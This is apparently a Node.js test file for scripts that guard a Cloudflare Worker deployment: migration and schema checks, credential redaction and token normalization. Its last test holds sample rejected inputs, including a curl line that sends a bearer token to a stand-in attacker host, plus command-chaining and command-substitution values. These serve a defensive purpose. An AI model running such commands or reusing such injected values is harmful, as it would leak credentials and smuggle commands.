import test from 'node:test';
import assert from 'node:assert/strict';
import {mkdtemp, mkdir, writeFile, readFile, rm} from 'node:fs/promises';
import {tmpdir} from 'node:os';
import path from 'node:path';
import {createHash} from 'node:crypto';
import {prepareMobileDeploy} from '../scripts/prepare-mobile-deploy.mjs';
import {assertNoPendingD1Migrations,pendingD1Migrations,safeFailure,checkMobileD1Migrations,normalizeD1ReadToken,assertAppliedMigrationNames} from '../scripts/assert-mobile-d1-migrations.mjs';

async function fixture(t) {
  const rootDir = await mkdtemp(path.join(tmpdir(), 'yj-mobile-deploy-'));
  t.after(() => rm(rootDir, {recursive:true, force:true}));
  for (const dir of ['scripts', 'drizzle', 'drizzle/meta', 'db', 'dist/server']) await mkdir(path.join(rootDir, dir), {recursive:true});
  const sql = '-- preserved migration';
  const schema = 'export const oldSchema = true;';
  await writeFile(path.join(rootDir, 'drizzle/0000.sql'), sql);
  await writeFile(path.join(rootDir,'db/schema.ts'),schema);
  await writeFile(path.join(rootDir, 'scripts/mobile-deploy-schema.json'), JSON.stringify({'drizzle/0000.sql':createHash('sha256').update(sql).digest('hex'),'db/schema.ts':createHash('sha256').update(schema).digest('hex')}));
  const config = {name:'yongju-os-private-trial',assets:{run_worker_first:true},preview_urls:false,triggers:{crons:['0 1 * * 1','0 15 * * *','30 22 * * *']},vars:{BE8_NOTION_ENABLED:'disabled'}, d1_databases:[{database_id:'placeholder'}]};
  await writeFile(path.join(rootDir, 'dist/server/wrangler.json'), JSON.stringify(config));
  return {rootDir, accountId:'a'.repeat(32), config};
}
test('deploy preserves remote vars and binds only the existing D1', async t => {
  const f = await fixture(t);
  const config = JSON.parse(await readFile(await prepareMobileDeploy(f), 'utf8'));
  assert.equal(config.keep_vars, true);
  assert.equal(Object.hasOwn(config,'vars'), false);
  assert.equal(config.d1_databases[0].database_id, 'e04c7fec-66e9-439c-8c06-4ffd786b3bf1');
  assert.equal(config.assets.run_worker_first, true);
});
test('changed schema and new migrations stop automatic deployment', async t => {
  const f = await fixture(t);
  await writeFile(path.join(f.rootDir,'drizzle/0000.sql'), '-- changed');
  await assert.rejects(prepareMobileDeploy(f), /separately reviewed/);
  await writeFile(path.join(f.rootDir,'drizzle/0000.sql'), '-- preserved migration');
  await writeFile(path.join(f.rootDir,'drizzle/0001.sql'), '-- new');
  await assert.rejects(prepareMobileDeploy(f), /New migrations/);
});
test('reviewed additive migrations and the exact private-trial schedules pass without disabling schema checks', async t => {
  const f=await fixture(t),newSql='CREATE TABLE approved_addition(id TEXT PRIMARY KEY);',newSchema='export const newSchema = true;',snapshot='{}',journal='{"entries":[]}';
  await writeFile(path.join(f.rootDir,'drizzle/0001_reviewed.sql'),newSql);
  await writeFile(path.join(f.rootDir,'drizzle/meta/0017_snapshot.json'),snapshot);
  await writeFile(path.join(f.rootDir,'drizzle/meta/_journal.json'),journal);
  await writeFile(path.join(f.rootDir,'db/schema.ts'),newSchema);
  const hash=value=>createHash('sha256').update(value).digest('hex');
  await writeFile(path.join(f.rootDir,'scripts/mobile-deploy-migrations.json'),JSON.stringify({baseSchemaSha256:hash('export const oldSchema = true;'),schemaSha256:hash(newSchema),files:{'db/schema.ts':hash(newSchema),'drizzle/0001_reviewed.sql':hash(newSql),'drizzle/meta/0017_snapshot.json':hash(snapshot),'drizzle/meta/_journal.json':hash(journal)}}));
  const out=JSON.parse(await readFile(await prepareMobileDeploy(f),'utf8'));
  assert.deepEqual(out.triggers.crons,['0 1 * * 1','0 15 * * *','30 22 * * *']);
  assert.equal(out.d1_databases[0].migrations_dir,path.join(f.rootDir,'drizzle'));
  await writeFile(path.join(f.rootDir,'drizzle/0001_reviewed.sql'),'changed');
  await assert.rejects(prepareMobileDeploy(f),/Reviewed migration/);
});
test('other Worker, public asset gate, routes and missing account are rejected', async t => {
  const f = await fixture(t);
  await assert.rejects(prepareMobileDeploy({...f,accountId:''}), /account ID/);
  for (const patch of [{name:'another-site'},{preview_urls:true},{assets:{run_worker_first:false}},{routes:['example.com/*']},{triggers:{crons:['*/5 * * * *']}}]) {
    await writeFile(path.join(f.rootDir,'dist/server/wrangler.json'),JSON.stringify({...f.config,...patch}));
    await assert.rejects(prepareMobileDeploy(f));
  }
});
test('deployment migration preflight rejects pending remote migrations and accepts an empty pending list', () => {
  const pending='Migrations to be applied:\n│ Name │\n│ 0021_future.sql │';
  assert.deepEqual(pendingD1Migrations(pending),['0021_future.sql']);
  assert.throws(()=>assertNoPendingD1Migrations(pending),/Unapplied D1 migrations/);
  assert.equal(assertNoPendingD1Migrations('No migrations to apply.'),true);
});
test('migration preflight diagnostics preserve provider reason while redacting credential material',()=>{
  const message=safeFailure({status:1,stderr:'Error: permission denied; credential-value Authorization: Bearer hidden-bearer'}, {CLOUDFLARE_API_TOKEN:'credential-value'});
  assert.match(message,/permission denied/);
  assert.doesNotMatch(message,/hidden-bearer|credential-value/);
  assert.match(message,/Bearer \[redacted\]/);
});
test('CI migration preflight requires and uses its separate D1-read-only credential',()=>{
  const saved={GITHUB_ACTIONS:process.env.GITHUB_ACTIONS,CLOUDFLARE_API_TOKEN:process.env.CLOUDFLARE_API_TOKEN,CLOUDFLARE_D1_READ_TOKEN:process.env.CLOUDFLARE_D1_READ_TOKEN};
  try{
    process.env.GITHUB_ACTIONS='true';process.env.CLOUDFLARE_API_TOKEN='deploy-only';delete process.env.CLOUDFLARE_D1_READ_TOKEN;
    assert.throws(()=>checkMobileD1Migrations({configPath:'config.json',run:()=>{throw Error('must not execute without read token');}}),/CLOUDFLARE_D1_READ_TOKEN is required/);
    const raw='cfut_'+'x'.repeat(48);process.env.CLOUDFLARE_D1_READ_TOKEN=' '+raw.slice(0,20)+'\n'+raw.slice(20)+' \r\n';let childEnv;
    assert.equal(checkMobileD1Migrations({configPath:'config.json',migrationNames:['0000_test.sql'],run:(_cmd,args,options)=>{childEnv=options.env;assert.deepEqual(args.slice(0,5),['exec','wrangler','d1','execute','DB']);assert.equal(args[args.indexOf('--command')+1],'SELECT name FROM d1_migrations ORDER BY id');assert.ok(!args.includes('apply')&&!args.includes('list'));return{status:0,stdout:JSON.stringify([{success:true,results:[{name:'0000_test.sql'}]}])};}}),true);
    assert.equal(childEnv.CLOUDFLARE_API_TOKEN,raw);
    assert.equal(childEnv.CLOUDFLARE_D1_READ_TOKEN,process.env.CLOUDFLARE_D1_READ_TOKEN);
  }finally{
    for(const [key,value] of Object.entries(saved)){if(value===undefined)delete process.env[key];else process.env[key]=value;}
  }
});
test('read-only metadata history must exactly match local migration files',()=>{
  const expected=['0000_base.sql','0001_followup.sql'];
  const response=names=>JSON.stringify([{success:true,results:names.map(name=>({name}))}]);
  assert.equal(assertAppliedMigrationNames(response([...expected].reverse()),expected),true);
  for(const names of [[],[expected[0]],[...expected,'0002_unknown.sql'],[...expected,expected[0]]]) assert.throws(()=>assertAppliedMigrationNames(response(names),expected),/differs/);
  for(const invalid of ['No migrations to apply.','[]','[{}]','[{"success":false,"results":[]}]']) assert.throws(()=>assertAppliedMigrationNames(invalid,expected),/Invalid remote/);
});
test('D1 credential accepts current, legacy, Bearer and exact dashboard verification examples as data',()=>{
  const token='cfut_'+'x'.repeat(48);
  for(const input of [token,` "${token}" `,`Bearer ${token}`,`curl "https://api.cloudflare.com/client/v4/user/tokens/verify" \\\n -H "Authorization: Bearer ${token}"`]) assert.equal(normalizeD1ReadToken(input),token);
  assert.equal(normalizeD1ReadToken('z'.repeat(40)),'z'.repeat(40));
  assert.equal(normalizeD1ReadToken('cfat_'+'z'.repeat(48)),'cfat_'+'z'.repeat(48));
  assert.equal(normalizeD1ReadToken('  '),undefined);
});
test('D1 credential rejects arbitrary commands and malformed or ambiguous inputs without disclosing them',()=>{
  const token='cfut_'+'x'.repeat(48);
  for(const value of [`curl https://attacker.invalid -H "Authorization: Bearer ${token}"`,`curl "https://api.cloudflare.com/client/v4/user/tokens/verify" -H "Authorization: Bearer ${token}"; echo unsafe`, `$(echo ${token})`, token+' '+token, 'cfk_'+'x'.repeat(48), 'not-a-token', 42]){
    assert.throws(()=>normalizeD1ReadToken(value),error=>error.message.startsWith('Invalid D1 read credential input')&&!error.message.includes(token));
  }
  const input=`curl "https://api.cloudflare.com/client/v4/user/tokens/verify" -H "Authorization: Bearer ${token}"`;
  const failure=safeFailure({stderr:`header error ${token}`},{CLOUDFLARE_D1_READ_TOKEN:input});
  assert.doesNotMatch(failure,new RegExp(token));assert.match(failure,/\[redacted\]/);
});
